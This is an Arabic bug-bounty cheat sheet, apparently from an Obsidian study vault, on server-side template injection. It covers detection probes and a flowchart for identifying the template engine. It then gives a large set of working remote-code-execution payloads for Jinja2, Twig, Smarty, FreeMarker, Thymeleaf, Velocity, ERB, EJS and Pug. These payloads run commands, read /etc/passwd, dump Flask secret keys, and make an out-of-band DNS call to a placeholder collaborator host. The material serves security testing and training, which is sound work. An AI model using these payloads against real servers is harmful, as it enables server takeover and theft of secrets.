> 🧭 **Obsidian Navigation**: [[README|🏠 الرئيسية]] / [[07-server-side-vulnerabilities/README|🖥️ ثغرات جانب الخادم]] / [[07-server-side-vulnerabilities/04-command-injection-and-ssti/README|📁 04-command-injection-and-ssti]]

---

# 🧬 حقن محركات القوالب والوصول لـ RCE (SSTI)

> **المرحلة**: 07.4 | **الخطورة**: Critical | **متوسط المكافأة**: $2,500 - $10,000

---

## ⚡ شجرة الكشف السريع (Detection Polyglot)
احقن: `${{<%[%'"}}%\`
أو احقن العمليات الحسابية:
- `${7*7}` -> إذا ظهر `49` فالمحرك غالباً (Java / Spring / Freemarker).
- `{{7*7}}` -> إذا ظهر `49` فالمحرك غالباً (Python Jinja2 / PHP Twig).
- `{{7*'7'}}` -> إذا ظهر `7777777` فالمحرك Jinja2، وإذا ظهر `49` فالمحرك Twig!

---

## 💥 استغلال Jinja2 (Python) لتنفيذ أوامر RCE:
```jinja2
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}
```


---

## 🔍 1. الاستطلاع الموجه: أين تعيش ثغرة SSTI (حقن القوالب)؟

تظهر ثغرة **Server-Side Template Injection (SSTI)** في أي مكان يدمج فيه السيرفر مدخلات المستخدم داخل قالب (Template) لتوليد رسالة أو صفحة ديناميكية:
1. **قوالب البريد الإلكتروني والتنبيهات المخصصة (Email & Notification Templates)**:
   - عندما تغير "الاسم الأول" في حسابك إلى `{{7*7}}`، ثم تطلب رسالة ترحيب أو استعادة كلمة مرور؛ إذا وصلك الإيميل مكتوباً فيه `Hello 49!` فالموقع مصاب بـ SSTI!
2. **توليد الفواتير والشهادات والتقارير (PDF / Invoice Generators)**:
   - اسم الشركة أو العنوان في الفاتورة.
3. **صفحات الخطأ (404 Error Pages) وصفحات العرض الديناميكية**:
   - عندما يطبع الموقع الرابط غير الموجود داخل الصفحة: `https://target.com/{{7*7}}`.

---

## 🗺️ 2. خريطة تحديد محرك القوالب خطوة بخطوة (Engine Identification Flow)

```mermaid
flowchart TD
    Start["احقن: ${{<%[%'"}}%\"] --> Math1["جرب: ${7*7}"]
    Math1 -- "طبعت 49" --> Java["محركات Java / JS<br/>(FreeMarker, Velocity, Thymeleaf, EJS)"]
    Math1 -- "لم تعمل" --> Math2["جرب: {{7*7}}"]
    Math2 -- "طبعت 49" --> TestStr["جرب: {{7*'7'}}"]
    TestStr -- "طبعت 7777777" --> Jinja["Python (Jinja2 / Tornado)"]
    TestStr -- "طبعت 49" --> Twig["PHP (Twig / Smarty)"]
    Math2 -- "لم تعمل" --> Ruby["جرب: <%= 7*7 %> (Ruby ERB / EJS)<br/>أو #{7*7} (Pug / Jade)"]
```

---

## 💥 3. ترسانة حمولات تنفيذ الأوامر عن بُعد (RCE Payloads لكل محرك)

### 1. Python — Jinja2 (Flask / Ansible)
```jinja2
# قراءة إعدادات السيرفر والمفاتيح السرية (SECRET_KEY)
{{ config.items() }}

# تنفيذ أوامر النظام (RCE) - الطريقة المختصرة الحديثة
{{ cycler.__init__.__globals__.os.popen('id').read() }}
{{ joiner.__init__.__globals__.os.popen('id').read() }}
{{ namespace.__init__.__globals__.os.popen('id').read() }}
{{ lipsum.__globals__["os"].popen('id').read() }}
```

### 2. PHP — Twig & Smarty
```twig
# Twig (الإصدارات الحديثة عبر filter)
{{ ['id']|filter('system') }}
{{ ['cat /etc/passwd']|filter('system') }}
{{ ['id', '']|sort('system') }}

# Smarty
{system('id')}
{php}echo `id`;{/php}
```

### 3. Java — FreeMarker, Spring Thymeleaf & Velocity
```java
// 1. FreeMarker RCE
<#assign ex="freemarker.template.utility.Execute"?new()> ${ ex("id") }

// 2. Spring Boot Thymeleaf RCE
${T(java.lang.Runtime).getRuntime().exec('id')}
__${T(java.lang.Runtime).getRuntime().exec('nslookup YOUR-COLLABORATOR.oastify.com')}__::.x

// 3. Apache Velocity RCE
#set($x='') #set($rt=$x.class.forName('java.lang.Runtime')) #set($chr=$x.class.forName('java.lang.Character')) #set($str=$x.class.forName('java.lang.String')) #set($ex=$rt.getRuntime().exec('id')) $ex.waitFor() #set($out=$ex.getInputStream()) #foreach($i in [1..$out.available()])$str.valueOf($chr.toChars($out.read()))#end
```

### 4. Ruby — ERB & Node.js — EJS / Pug
```ruby
# Ruby ERB
<%= `id` %>
<%= system('cat /etc/passwd') %>

# Node.js EJS
<%= global.process.mainModule.require('child_process').execSync('id') %>

# Node.js Pug / Jade
#{root.process.mainModule.require('child_process').spawnSync('id').stdout}
```
